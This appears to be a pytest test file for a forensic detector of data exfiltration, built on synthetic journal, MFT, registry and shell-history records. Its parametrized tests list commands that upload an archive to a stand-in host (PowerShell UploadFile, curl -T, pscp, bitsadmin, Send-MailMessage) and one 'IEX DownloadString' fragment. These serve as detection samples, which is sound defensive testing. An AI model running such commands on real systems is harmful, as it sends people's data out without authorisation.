"""Data gathered, packed, sent or wiped, listed by code. All names are invented."""
import csv

import pytest

from mcp_server.tools import movement
from mcp_server.tools.groups import group_rows

_BIG = 80 * 1024 * 1024


def _write(path, columns, rows):
    with path.open("w", newline="") as fh:
        writer = csv.DictWriter(fh, columns, restval="")
        writer.writeheader()
        writer.writerows(rows)
    return path


def _change(name, reasons, entry, folder=".\\Temp\\stage", time="2024-03-03 03:00:00"):
    return {"Name": name, "UpdateReasons": reasons, "EntryNumber": str(entry), "SequenceNumber": "1",
            "ParentPath": folder, "UpdateTimestamp": time + ".0000000"}


def _record(entry, size, name="x", folder=".", sequence=1, in_use=True, made="2024-03-03 02:00:00"):
    return {"EntryNumber": str(entry), "SequenceNumber": str(sequence), "InUse": str(in_use),
            "FileSize": str(size), "FileName": name, "ParentPath": folder, "IsAds": "False",
            "Created0x10": made, "Created0x30": made}


def _run(tmp_path, changes, records=()):
    journal = _write(tmp_path / "j.csv", list(_change("a", "b", 1)), changes)
    mft = _write(tmp_path / "m.csv", list(_record(1, 1)), records or [_record(1, 1)])
    return movement.from_journal(journal, mft)


def _of(items, kind):
    return [i for i in items if i["kind"] == "files: " + kind]


def test_large_archives_are_listed_and_small_ones_are_not(tmp_path):
    items = _run(tmp_path, [
        _change("big.zip", "FileCreate", 5), _change("tiny.zip", "FileCreate", 6),
        _change("gone.rar", "FileCreate", 7),
    ], [_record(5, _BIG), _record(6, 1000),
        _record(9, _BIG, "older.7z", ".\\Temp", made="2020-01-01 00:00:00")])
    found = {i["name"]: i["runs"] for i in _of(items, "large archive")}
    assert found == {".\\Temp\\stage\\big.zip": f"{_BIG} bytes",
                     ".\\Temp\\stage\\gone.rar": "size no longer recorded",
                     ".\\Temp\\older.7z": f"{_BIG} bytes"}


def test_a_deleted_archive_keeps_its_size(tmp_path):
    items = _run(tmp_path, [_change("out.zip", "FileCreate", 5)],
                 [_record(5, _BIG, sequence=2, in_use=False)])
    assert _of(items, "large archive")[0]["runs"] == f"{_BIG} bytes"


def test_many_data_files_in_one_folder(tmp_path):
    changes = [_change(f"doc{n}.docx", "FileCreate", 100 + n, f".\\Temp\\stage\\host{n % 4}",
                       f"2024-03-03 03:{n % 10:02}:00") for n in range(60)]
    spread = [_change(f"pic{n}.jpg", "FileCreate", 300 + n, ".\\Temp\\slow",
                      f"2024-03-{n % 28 + 1:02} 03:00:00") for n in range(60)]
    programs = [_change(f"lib{n}.dll", "FileCreate", 500 + n, ".\\Tools\\app") for n in range(60)]
    found = _of(_run(tmp_path, changes + spread + programs), "many files gathered in one folder")
    assert [(i["name"], i["count"]) for i in found] == [(".\\Temp\\stage", 60)]


def test_a_document_deleted_and_made_again(tmp_path):
    folder = ".\\Shares\\team"
    items = _run(tmp_path, [
        _change("plan.docx", "FileDelete|Close", 5, folder),
        _change("plan.docx", "FileCreate", 6, folder, "2024-03-03 03:02:00"),
        _change("old.docx", "FileDelete|Close", 7, folder),
        _change("old.docx", "FileCreate", 8, folder, "2024-03-05 03:00:00"),   # days later
        _change("scratch.tmp", "FileDelete|Close", 9, folder),
        _change("scratch.tmp", "FileCreate", 10, folder),
    ], [_record(5, 100, sequence=2, in_use=False), _record(6, 900)])
    found = _of(items, "deleted and made again under the same name")
    assert [(i["name"], i["runs"]) for i in found] == [
        (".\\Shares\\team\\plan.docx", "before 100 bytes, after 900 bytes")]


def test_wiped_files_are_listed_by_folder_with_their_first_names(tmp_path):
    changes = []
    for number, name in enumerate(("a.db", "b.db"), start=5):
        changes += [_change(name, "DataOverwrite|Close", number),
                    _change(name, "RenameOldName", number),
                    _change("stageAAAAAAAAAA.AAA", "RenameNewName", number),
                    _change("stageZZZZZZZZZZ.ZZZ", "FileDelete|Close", number)]
    changes += [_change("keep.db", "DataOverwrite|Close", 9), _change("keep.db", "FileDelete", 9)]
    found = _of(_run(tmp_path, changes), "wiped")
    assert [(i["name"], i["runs"], i["count"]) for i in found] == [(".\\Temp\\stage", "a.db, b.db", 2)]


def test_an_upload_page_in_the_browser_cache(tmp_path):
    cache = ".\\Users\\kim\\AppData\\Local\\Microsoft\\Windows\\INetCache\\IE\\AB12"
    items = _run(tmp_path, [_change("upload_form[1].htm", "FileCreate", 5, cache),
                            _change("logo[1].png", "FileCreate", 6, cache),
                            _change("upload_form.htm", "FileCreate", 7)])
    found = _of(items, "upload page in the browser cache")
    assert [(i["name"], i["account"]) for i in found] == [("upload_form.htm", "kim")]


def test_typed_addresses_and_network_drives():
    def row(category, key, value, data):
        return {"Category": category, "KeyPath": key, "ValueName": value, "ValueData": data,
                "LastWriteTimestamp": "2024-03-03 03:00:00.0000000"}
    items = movement.from_hive_rows([
        row("Web", "ROOT\\TypedURLs", "url1", "http://files.example.net/"),
        row("Web", "ROOT\\TypedURLs", "url2", "http://older.example.net/"),
        row("Web", "ROOT\\TypedURLs", "url3", "http://go.microsoft.com/fwlink/?LinkId=1"),
        row("Network", "ROOT\\Network\\z", "RemotePath", "\\\\store.example.net\\drop"),
        row("Network", "ROOT\\MountPoints2\\##store.example.net#drop", "_LabelFromReg", ""),
        row("Network", "ROOT\\MountPoints2\\{guid}", "BaseClass", "Drive"),
    ], "kim", "f.csv")
    assert [(i["name"], i["time_utc"]) for i in items] == [
        ("http://files.example.net/", "2024-03-03 03:00:00"),
        ("http://older.example.net/", ""),  # the key's time is the newest address's
        ("\\\\store.example.net\\drop", "2024-03-03 03:00:00"),
        ("\\\\store.example.net\\drop", "2024-03-03 03:00:00"),
    ]


@pytest.mark.parametrize("command", [
    "(New-Object Net.WebClient).UploadFile('http://x.example/', 'a.zip')",
    "Invoke-WebRequest -Uri http://x.example -Method Post -InFile a.zip",
    "curl.exe -s -T a.zip ftp://x.example/", "pscp.exe -pw x a.zip kim@x.example:/tmp",
    "ftp.exe -n -s:cmds.txt x.example", "bitsadmin /transfer j /upload http://x.example/a a.zip",
    "Send-MailMessage -To a@x.example -Attachments a.zip",
])
def test_commands_that_send_a_file(command):
    found = movement.upload_commands([("2024-03-03 03:00:00", "kim", command, "f.csv")])
    assert [i["kind"] for i in found] == ["files: command that sends a file"]


@pytest.mark.parametrize("command", [
    "Invoke-WebRequest -Uri http://x.example -OutFile a.zip", "curl -O http://x.example/a.zip",
    "ftp.exe x.example", "Get-Content upload.log", "copy a.zip d:\\scp\\", "IEX $s.DownloadString('u')",
])
def test_downloads_and_reading_are_not_sending(command):
    assert movement.upload_commands([("", "kim", command, "f.csv")]) == []


def test_powershell_history_files_are_read(tmp_path):
    history = tmp_path / "ps_history" / "kim"
    history.mkdir(parents=True)
    (history / "ConsoleHost_history.txt").write_text("dir\npscp a.zip kim@x.example:/tmp\n")
    commands = movement.Commands()
    commands.add_text_files(tmp_path / "ps_history")
    assert [(c[1], c[2]) for c in commands.found] == [("kim", "pscp a.zip kim@x.example:/tmp")]


def test_without_a_journal_the_gap_is_said(tmp_path):
    items, not_checked, failed = movement.list_movement(tmp_path, tmp_path / "run", movement.Commands())
    assert items == [] and not failed
    assert any("change journal was not extracted" in n for n in not_checked)


def test_wipes_in_one_part_of_the_disk_are_one_group():
    rows = [{"kind": "files: wiped", "name": f".\\Temp\\stage\\data\\{folder}", "runs": "a.db"}
            for folder in ("one", "two", "three")]
    groups = group_rows(rows)
    assert [(g["section"], len(g["rows"])) for g in groups] == [
        ("data gathered, packed, sent or wiped", 3)]
